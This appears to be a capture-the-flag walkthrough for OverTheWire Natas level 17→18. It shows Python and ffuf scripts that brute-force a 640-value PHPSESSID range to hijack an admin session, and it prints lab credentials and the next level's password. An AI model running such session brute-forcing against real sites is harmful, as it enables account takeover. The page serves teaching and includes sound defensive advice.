---
title: "OverTheWire Natas — Level 17 → 18"
description: "A step by step tutorial for OverTheWire Natas Level 17 → 18."
pubDate: "2024-03-27"
slug: "overTheWire-Natas-Level-17-to-18"
category: "Web"
series: "natas"
seriesOrder: 18
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas18.html"
comments: true
readingTime: 4
---

## Login

URL: <http://natas18.natas.labs.overthewire.org>  
Credentials: **natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ**

```bash
# Using curl (optional):
curl -u natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ \
  http://natas18.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-17-to-18/homepage.jpg)

---

## Task

Inspecting the source code shows that logging in as `admin` through the form is deliberately blocked, yet the session logic still checks for an authenticated admin flag stored inside **PHPSESSID**. Worse, instead of letting PHP generate normal session tokens, the application assigns IDs sequentially/randomly inside a tiny range: **1 to 640**.

If an active admin session already lives on disk (created by the challenge environment or another solver's admin cookie), brute-forcing all 640 numbers lets us step straight into it.

---

## Under the Hood: PHP Session Files & Shrunken Entropy

Here is the core logic from the level source:

```php
$maxid = 640;

function createID($user) {
  global $maxid;
  return rand(1, $maxid);
}

if ($_SESSION["admin"] == 1) {
  print "You are an admin...";
}
```

Normally, PHP's `session_start()` reads OS entropy (`/dev/urandom`) to mint a high-entropy token (typically 26–32 alphanumeric characters, ~128+ bits) and maps `PHPSESSID=<token>` to a server-side serialized file like `/var/lib/php/sessions/sess_<token>`.

Here, the developer calls `session_id(createID(...))` *before* `session_start()`, collapsing a `2^128` keyspace down to just **640 integers**:

```text
Client sends: Cookie: PHPSESSID=119
       │
       ▼
PHP skips token generation and opens server file:
  /var/lib/php/sessions/sess_119  ──▶  admin|i:1;
       │
       ▼
$_SESSION["admin"] == 1  ──▶  Prints natas19 credentials!
```

Two important mechanics make this easy to exploit:

* **Zero credential verification on session lookup:** Once PHP finds a matching `sess_<sid>` file on disk, it acquires an exclusive file lock (`flock`) for the duration of the request and deserializes `$_SESSION` immediately into memory. It never checks your source IP, User-Agent, or original login password again.
* **Hijacking vs. creation:** Notice we aren't logging in as `admin` ourselves — the form blocks that. Instead, we are **hijacking** an existing session slot (`PHPSESSID=119` in my run) where `$_SESSION["admin"] = 1` was already stored on the server. When you send an unused ID like `42`, `session_start()` simply initializes an empty session array, so `$_SESSION["admin"]` is unset and falls back to the login prompt.
* **Non-CSPRNG randomness doesn't even matter at this scale:** `rand()` isn't cryptographically secure (historically backed by libc's predictable PRNG), but with `$maxid = 640`, you don't even have to predict the PRNG state — iterating every integer takes seconds.

---

## Solution

### Step 1: Python brute force

```python
import requests

URL = "http://natas18.natas.labs.overthewire.org/index.php"
s = requests.Session()
s.auth = ('natas18', '6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ')

for sid in range(1, 641):
    r = s.get(URL, cookies={"PHPSESSID": str(sid)})
    if "Login as an admin" not in r.text:
        print(f"[+] Admin session found! PHPSESSID={sid}\n")
        print(r.text)
        break
```

How it works:

* `requests.Session()` reuses the underlying TCP connection and attaches the HTTP Basic Auth header on every call.
* Passing `cookies={"PHPSESSID": str(sid)}` overrides the session cookie per request across `1..640` inclusively.
* Every non-admin session renders `"Login as an admin to retrieve credentials for natas19"`. The moment that string vanishes (and HTTP 200 succeeds), we've landed on an authenticated admin session file.

---

## Speeding It Up (`ThreadPoolExecutor` & `ffuf`)

Scanning 640 IDs sequentially takes around 15–30 seconds depending on latency. If you want results in ~2 seconds, either use `ffuf` straight from your terminal:

```bash
ffuf -u http://natas18.natas.labs.overthewire.org/index.php \
  -H "Authorization: Basic $(printf 'natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ' | base64)" \
  -b "PHPSESSID=FUZZ" \
  -w <(seq 1 640) \
  -fr "Login as an admin"
```

Or run a quick 10-thread sweep in Python with `concurrent.futures.ThreadPoolExecutor`. Notice one subtle trick if you parallelize with `requests`: avoid sharing a single `Session.cookies` jar across threads when the server sends back `Set-Cookie` headers, and check the **positive** match (`"You are an admin" in r.text`) rather than only checking the absence of `"Login as an admin"`:

```python
from concurrent.futures import ThreadPoolExecutor
import requests

URL = "http://natas18.natas.labs.overthewire.org/index.php"
AUTH = ("natas18", "6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ")

def check(sid):
    r = requests.get(URL, auth=AUTH, cookies={"PHPSESSID": str(sid)})
    return (sid, r.text) if "You are an admin" in r.text else None

with ThreadPoolExecutor(max_workers=10) as pool:
    for hit in filter(None, pool.map(check, range(1, 641))):
        print(f"[+] PHPSESSID={hit[0]}\n{hit[1]}")
        break
```

Checking `"You are an admin"` directly prevents false stops if a single request hits a transient `502`/`503` gateway error page that happens not to contain `"Login as an admin"`.

---

## Output

```
[+] Admin session found! PHPSESSID=119

You are an admin. The credentials for the next level are:
Username: natas19
Password: tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr
```

![output](/assets/images/natas/level-17-to-18/output.jpg)

---

## Password

```
tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr
```

---

## Troubleshooting

* **Loop finishes with no admin found?** → Double-check `range(1, 641)` (Python's `range` stops before the upper bound) and ensure your `PHPSESSID` cookie name is exact.
* **Script stops early on HTML without credentials?** → A transient HTTP error won't contain `"Login as an admin"`; tighten the condition to `if "You are an admin" in r.text:` so only genuine hits break the loop.
* **Cookies getting stuck between requests?** → If you use `requests.Session()`, explicit `cookies={"PHPSESSID": ...}` overrides `s.cookies` on that call, or you can call `s.cookies.clear()` if you prefer manual cookie control.
* **No active session at all?** → In shared labs, sessions can occasionally be garbage-collected; simply re-run the scan or test after submitting the login form once.

---

## Defender's View

A session token *is* a temporary password — its security relies entirely on being unguessable. Never replace runtime CSPRNG session IDs with small integers, timestamps, sequential database IDs, or `rand()`. Keep the framework's default cryptographically random generator (at least 128 bits of entropy), enforce `HttpOnly`, `Secure`, and `SameSite` cookie attributes, and call `session_regenerate_id(true)` after authentication to prevent session fixation.

---

**Nice 🎉** That’s how you brute-forced PHP sessions to hijack an admin account.
On to **natas19** 🚀

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/protections/sui.gif)
